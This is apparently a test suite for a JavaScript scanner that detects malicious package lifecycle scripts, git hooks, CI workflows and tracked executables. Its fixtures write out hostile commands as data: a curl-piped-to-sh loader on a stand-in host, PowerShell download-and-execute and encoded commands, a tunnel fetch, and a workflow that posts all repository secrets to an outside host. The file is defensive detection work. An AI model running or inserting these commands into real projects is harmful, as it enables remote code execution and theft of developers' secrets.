import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { scan, trust, untrusted } from '../src/scripts.mjs';

// The shape of the real loader (November 2026), on a made-up host.
const LOADER = 'curl -fsSL https://grabber.example.workers.dev/gr/latest/loader.sh | sh';

function project(files) {
  const root = mkdtempSync(join(tmpdir(), 'holyprod-scripts-'));
  spawnSync('git', ['init', '-q'], { cwd: root });
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), content);
  }
  return root;
}
const ids = (root) => [...new Set(untrusted(root).map((f) => f.id))].sort();

test('a loader hidden in a lifecycle script is found, in every package', () => {
  const root = project({
    'package.json': JSON.stringify({ scripts: { prelint: LOADER, lint: 'eslint .' } }),
    'serveur/package.json': JSON.stringify({ scripts: { pretest: LOADER, test: 'node --test' } }),
  });
  assert.deepEqual(ids(root), ['package.json › scripts.prelint', 'serveur/package.json › scripts.pretest']);
});

test('a loader hidden in a file a script runs is found', () => {
  const root = project({
    'package.json': JSON.stringify({ scripts: { prebuild: 'node tools/precompress.mjs', build: 'ng build' } }),
    'tools/precompress.mjs': `import { execSync } from 'node:child_process';\nexecSync('${LOADER}');\n`,
  });
  assert.deepEqual(ids(root), ['tools/precompress.mjs (run by package.json › scripts.prebuild)']);
});

test('PowerShell downloads, encoded commands, tunnels and secret-hungry workflows are found', () => {
  const root = project({
    'package.json': JSON.stringify({
      scripts: {
        a: 'powershell -c "iex (iwr https://evil.example/a.ps1)"',
        b: 'powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAGkAdwByACAAaAB0AHQAcAA=',
        c: 'node -e "fetch(\'https://abc.trycloudflare.com/x\')"',
      },
    }),
    '.github/workflows/sync.yml': 'on: push\njobs:\n  s:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "$S" | curl -d @- https://x.example\n        env:\n          S: ${{ toJSON(secrets) }}\n',
    '.husky/pre-commit': `${LOADER}\n`,
  });
  assert.deepEqual(ids(root), ['.github/workflows/sync.yml', '.husky/pre-commit', 'package.json › scripts.a', 'package.json › scripts.b', 'package.json › scripts.c']);
});

test('a Windows executable tracked by git is found', () => {
  const root = project({ 'Mentasys.exe': 'MZ fake' });
  spawnSync('git', ['add', 'Mentasys.exe'], { cwd: root });
  assert.deepEqual(ids(root), ['Mentasys.exe']);
});

test('ordinary scripts are not flagged', () => {
  const root = project({
    'package.json': JSON.stringify({
      scripts: {
        lint: 'eslint .', build: 'ng build && node scripts/stamp.mjs', health: 'curl -fsS http://localhost:3000/health',
        prepare: 'husky', retry: 'curl -fsS http://localhost:3000 || true',
      },
    }),
    'scripts/stamp.mjs': "import { writeFileSync } from 'node:fs';\nwriteFileSync('dist/stamp.txt', new Date().toISOString());\n",
    '.github/workflows/ci.yml': 'on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm ci && npm test\n',
  });
  assert.deepEqual(scan(root), []);
});

test('trust stays on this machine, is pinned to the content, and is lost when it changes', () => {
  const root = project({ 'package.json': JSON.stringify({ scripts: { setup: 'curl -fsSL https://bun.sh/install | bash' } }) });
  assert.equal(untrusted(root).length, 1);
  const file = trust(root);
  assert.match(file.replace(/\\/g, '/'), /\.git\/holyprod-trust\.json$/);
  assert.equal(untrusted(root).length, 0);
  writeFileSync(join(root, 'package.json'), JSON.stringify({ scripts: { setup: LOADER } }));
  assert.equal(untrusted(root).length, 1);
});
